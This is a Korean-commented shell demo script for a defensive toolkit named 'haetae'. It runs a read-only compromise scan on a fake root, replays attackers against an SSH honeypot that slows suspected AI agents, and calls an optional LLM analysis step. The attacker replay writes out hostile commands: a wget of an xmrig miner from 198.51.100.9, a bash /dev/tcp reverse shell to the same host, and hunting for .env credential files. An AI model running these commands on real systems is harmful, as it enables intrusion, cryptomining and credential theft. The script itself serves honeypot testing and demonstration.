#!/bin/sh
# 채점·시연용 한 번 실행: ./demo.sh   (Ubuntu 24.04, root·Docker·sshd 설정 변경 없이 실행 폴더 안에서만 동작)
#   AI 단계는 OPENAI_API_KEY 환경변수 또는 실행 파일 옆의 openai_key.key 가 있을 때 실행된다.
#   HAETAE_LANG=en ./demo.sh → 영어 출력
cd "$(dirname "$0")" || exit 1
export HAETAE_LANG="${HAETAE_LANG:-ko}"
export HAETAE_TRAP_DIR="$PWD/trapdata"
hr() { printf '\n\033[1m━━ %s ━━\033[0m\n' "$1"; }
row() { awk -F '\t' '{ printf "  %-6s %-13s %-34s %s\n", $1, $2, $3, $4 }'; }

for b in haetae haetae-trap haetaed llm_helper; do
  [ -x "$b" ] || { echo "실행 파일 $b 이 없습니다. make 로 빌드하세요."; exit 1; }
done
if ldd ./llm_helper 2>/dev/null | grep -q 'not found'; then
  echo "라이브러리가 없습니다: sudo apt install libcurl4t64 libjson-c5"; exit 1
fi

cleanup() {
  [ -f trapdata/haetaed.pid ] && kill "$(cat trapdata/haetaed.pid)" 2>/dev/null
  sh demo/clean.sh >/dev/null 2>&1
}
trap cleanup EXIT
trap 'exit 130' INT TERM

hr "1/6 준비: 침해된 가짜 서버(demo/root)와 허니팟 데이터 폴더(trapdata)"
sh demo/setup.sh >/dev/null || exit 1        # 가짜 루트에 침해 흔적을 심는다. 실제 /etc 는 건드리지 않음
rm -rf trapdata && mkdir -p trapdata/sessions trapdata/spool trapdata/log
cp -r decoy/template decoy/profile.conf trapdata/
./haetaed && echo "  수집 데몬 haetaed 시작 (메시지 큐 → trapdata/log, 공유 메모리 통계)"

hr "2/6 관리자 점검: 읽기 전용 도구 (HIGH 결과만, 도구당 2줄)"
for t in authlog logins persist cron sudoers "suid /" cpu ports; do
  HAETAE_ROOT=demo/root ./haetae --tool $t | grep '^HIGH' | head -2
done | row

hr "3/6 허니팟: 공격자 2명 재현 (sshd 가 넘겨주는 SSH_CONNECTION 을 흉내)"
echo "  [사람] 대화형 로그인 → 미끼 .env 열람 → 채굴기 다운로드 → 리버스 셸 시도"
printf '%s\n' 'id' 'ls -la' 'cat app/.env' 'wget http://198.51.100.9/xmrig.tar.gz' \
  'bash -i >& /dev/tcp/198.51.100.9/4444 0>&1' 'exit' |
  SSH_CONNECTION="198.51.100.20 50000 10.0.3.12 22" ./haetae-trap >/dev/null 2>&1
echo "  [AI 에이전트] ssh host '명령' 연속 호출. AI 신호가 2개 쌓이면 tarpit 이 응답을 늦춘다"
for c in 'cat /etc/agent-policy 2>/dev/null' 'id && hostname 2>/dev/null' \
         'find / -name "*.env" 2>/dev/null | head -5' 'cat ~/app/.env 2>/dev/null' 'ls -la ~/.ssh 2>/dev/null'; do
  t0=$(date +%s%N)
  out=$(SSH_CONNECTION="203.0.113.50 50122 10.0.3.12 22" SSH_ORIGINAL_COMMAND="$c" ./haetae-trap 2>&1)
  ms=$(( ($(date +%s%N) - t0) / 1000000 ))
  printf '    %-40s 응답 %5d ms\n' "$c" "$ms"
  case "$c" in *app/.env*) echo "$out" | grep -m1 DB_PASSWORD | sed 's/^/      에이전트가 받은 미끼 → /';; esac
done

hr "4/6 허니팟 분석: 세션 요약 (AI 신호, tarpit 누적 시간, 미끼 열람)"
sleep 1
./haetae --tool trap_sessions | awk -F '\t' '{ printf "  %-5s %s\n    %s\n", $1, $3, $4 }'
ai=$(./haetae --tool trap_sessions | awk -F '\t' '/ip=203.0.113.50/ { print $3; exit }')
[ -n "$ai" ] && { hr "IOC · AI 에이전트 세션 $ai"; ./haetae --tool trap_iocs "$ai" | row; }

hr "5/6 시스템 콜 추적 예시 (--trace, 일부)"
HAETAE_ROOT=demo/root ./haetae --trace --tool procs 2>&1 >/dev/null | grep '^\[trace\]' | head -8 | sed 's/^/  /'
SSH_CONNECTION="203.0.113.50 50122 10.0.3.12 22" SSH_ORIGINAL_COMMAND='whoami' ./haetae-trap --trace 2>&1 >/dev/null |
  grep -E 'msgsnd|clock_nanosleep|fcntl' | head -4 | sed 's/^/  /'

key_file=0; [ -r openai_key.key ] && key_file=1
if [ -n "$OPENAI_API_KEY" ] || [ $key_file = 1 ]; then
  hr "6/6 AI 분석 (LLM 이 허용목록의 읽기 전용 도구만 호출해 결론과 FIX 제안)"
  printf '%s\n' '이 서버의 침해 흔적과 허니팟에 잡힌 공격자를 함께 요약하고, 사람인지 AI인지와 대응 방안을 알려줘' '/exit' |
    HAETAE_ROOT=demo/root ./haetae 2>&1 | grep -v '^haetae>'
else
  hr "6/6 AI 분석 — 건너뜀 (키 없음: export OPENAI_API_KEY=... 또는 이 폴더에 openai_key.key)"
fi

hr "직접 해보기"
echo "  HAETAE_ROOT=demo/root ./haetae          분석 CLI (자연어 질문, /scan, /help)   ※ make demo-env 후"
echo "  make trap-local && HAETAE_TRAP_DIR=trapdata ./haetae-trap --local   공격자가 보는 미끼 셸"
echo "  자세한 안내: README.txt"
